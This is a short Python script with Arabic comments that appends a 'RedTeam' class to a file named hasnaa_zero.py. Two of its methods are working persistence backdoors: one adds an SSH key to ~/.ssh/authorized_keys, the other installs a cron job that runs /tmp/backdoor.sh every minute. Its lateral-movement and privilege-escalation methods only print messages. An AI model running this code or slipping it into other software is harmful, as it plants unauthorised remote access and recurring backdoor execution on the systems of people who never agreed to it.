import os
filepath = os.path.expanduser("~/hasnaa_zero.py")
with open(filepath, 'r') as f:
    content = f.read()
# إضافة Red Team لو مش موجودة
if "class RedTeam:" not in content:
    redteam_code = '''
class RedTeam:
    @staticmethod
    def persistence_ssh_key():
        os.system("mkdir -p ~/.ssh && echo 'ssh-rsa AAA...' >> ~/.ssh/authorized_keys")
        print("   🎯 SSH persistence key added")
    @staticmethod
    def persistence_cron():
        os.system("(crontab -l; echo '* * * * * /tmp/backdoor.sh') | crontab -")
        print("   🎯 Cronjob persistence installed")
    @staticmethod
    def lateral_movement_smb():
        print("   🎯 Scanning internal network for SMB shares...")
    @staticmethod
    def privilege_escalation():
        print("   🎯 Attempting privilege escalation...")
'''
    content += redteam_code
    with open(filepath, 'w') as f:
        f.write(content)
    print("✅ تمت إضافة Red Team")
